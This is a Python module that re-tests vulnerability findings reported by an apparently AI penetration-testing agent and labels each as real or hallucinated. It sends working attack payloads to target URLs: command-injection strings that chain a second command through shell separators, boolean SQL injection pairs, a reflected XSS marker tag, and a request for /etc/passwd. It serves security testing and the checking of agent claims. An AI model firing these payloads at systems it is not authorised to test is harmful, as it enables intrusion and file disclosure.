import re
import secrets

from tools.tools import _session


def _clean_param(parameter: str) -> str:
    """Keep only the raw parameter name: 'ip (POST)' -> 'ip', 'id (GET)' -> 'id'."""
    if not parameter:
        return parameter
    return re.split(r"[\s(]", parameter.strip())[0]


# --- Command injection -------------------------------------------------------

_CMDI_SEPARATORS = [";", "&&", "||", "|", "\n", "`", "&"]


def _reuse_separator(agent_payload: str) -> str:
    """Find the command separator the agent's working payload used (fallback ';')."""
    for sep in _CMDI_SEPARATORS:
        if sep in (agent_payload or ""):
            return sep
    return ";"


def verify_command_injection(finding: dict, extra_fields: dict = None) -> dict:
    """Re-test command injection by reusing the agent's separator and injecting
    our own computed proof through it."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])
    sep = _reuse_separator(finding.get("payload", ""))

    a = secrets.randbelow(90000) + 10000
    b = secrets.randbelow(90000) + 10000
    expected = str(a * b)

    payload = f"127.0.0.1{sep} echo PROOF=$(({a}*{b}))"
    data = {parameter: payload}
    if extra_fields:
        data.update(extra_fields)

    try:
        resp = _session.post(url, data=data, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": expected, "error": str(e)}

    return {"verified": expected in resp.text, "expected": expected, "payload": payload, "status": resp.status_code}


# --- SQL injection (in-band and blind share this logic) ----------------------

def _verify_sql_injectable(finding: dict, extra_fields: dict = None) -> dict:
    """Confirm SQL injection by a true/false boolean differential, reusing the
    agent's context (quoted vs numeric) and trying both HTTP methods."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])
    context = "quote" if "'" in (finding.get("payload") or "") else "numeric"

    a = secrets.randbelow(90000) + 10000
    b = a + 1  # guaranteed different
    if context == "quote":
        true_p, false_p = f"1' AND '{a}'='{a}", f"1' AND '{a}'='{b}"
    else:
        true_p, false_p = f"1 AND {a}={a}", f"1 AND {a}={b}"

    def send(method, value):
        fields = {parameter: value}
        if extra_fields:
            fields.update(extra_fields)
        try:
            if method == "GET":
                return _session.get(url, params=fields, timeout=30)
            return _session.post(url, data=fields, timeout=30)
        except Exception:
            return None

    for method in ("GET", "POST"):
        t = send(method, true_p)
        f = send(method, false_p)
        if t is None or f is None:
            continue
        if (t.status_code, t.text) != (f.status_code, f.text):
            return {"verified": True, "expected": f"true/false differential ({context}, {method})"}

    return {"verified": False, "expected": f"true/false differential ({context})"}


def verify_xss_reflected(finding: dict, extra_fields: dict = None) -> dict:
    """Confirm reflected XSS at the HTTP level: a unique tag comes back UNENCODED.
    Note: proves unsanitized HTML reflection, not browser execution."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])
    marker = f"<xss{secrets.token_hex(4)}>"

    params = {parameter: marker}
    if extra_fields:
        params.update(extra_fields)

    try:
        resp = _session.get(url, params=params, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": marker, "error": str(e)}

    return {"verified": marker in resp.text, "expected": marker}


def verify_lfi(finding: dict, extra_fields: dict = None) -> dict:
    """Confirm local file read: request /etc/passwd and look for 'root:x:0:0:'."""
    url = finding["url"]
    parameter = _clean_param(finding["parameter"])
    marker = "root:x:0:0:"

    params = {parameter: "/etc/passwd"}
    if extra_fields:
        params.update(extra_fields)

    try:
        resp = _session.get(url, params=params, timeout=30)
    except Exception as e:
        return {"verified": False, "expected": marker, "error": str(e)}

    return {"verified": marker in resp.text, "expected": marker}


def verify_shell(run) -> dict:
    """Confirm a live shell truly executes commands, via a computed proof."""
    a = secrets.randbelow(90000) + 10000
    b = secrets.randbelow(90000) + 10000
    expected = str(a * b)
    out = run(f"echo PROOF=$(({a}*{b}))")
    return {"verified": expected in out, "expected": expected}


# --- Registry ----------------------------------------------------------------

VERIFIERS = {
    "command_injection": verify_command_injection,
    "sqli": _verify_sql_injectable,
    "sqli_blind": _verify_sql_injectable,
    "xss_reflected": verify_xss_reflected,
    "file_inclusion": verify_lfi,
}

ALIASES = {
    "os_command_injection": "command_injection",
    "command-injection": "command_injection",
    "cmdi": "command_injection",
    "rce": "command_injection",
    "sql_injection": "sqli",
    "sql-injection": "sqli",
    "sqlinjection": "sqli",
    "blind_sqli": "sqli_blind",
    "blind_sql_injection": "sqli_blind",
    "sql_injection_blind": "sqli_blind",
    "boolean_blind_sqli": "sqli_blind",
    "reflected_xss": "xss_reflected",
    "xss": "xss_reflected",
    "xss_r": "xss_reflected",
    "lfi": "file_inclusion",
    "local_file_inclusion": "file_inclusion",
    "path_traversal": "file_inclusion",
}


def _canonical(vuln_type: str) -> str:
    key = (vuln_type or "").strip().lower().replace(" ", "_")
    return ALIASES.get(key, key)


def classify_finding(finding: dict, extra_fields: dict = None) -> dict:
    """Classify one reported finding as REAL / HALLUCINATED / UNVERIFIED."""
    vuln_type = _canonical(finding.get("vuln_type"))
    verifier = VERIFIERS.get(vuln_type)
    if verifier is None:
        return {"label": "UNVERIFIED", "reason": f"no oracle for '{finding.get('vuln_type')}'"}

    verdict = verifier(finding, extra_fields=extra_fields)
    if verdict.get("error"):
        return {"label": "ERROR", **verdict}

    verdict["label"] = "REAL" if verdict["verified"] else "HALLUCINATED"
    return verdict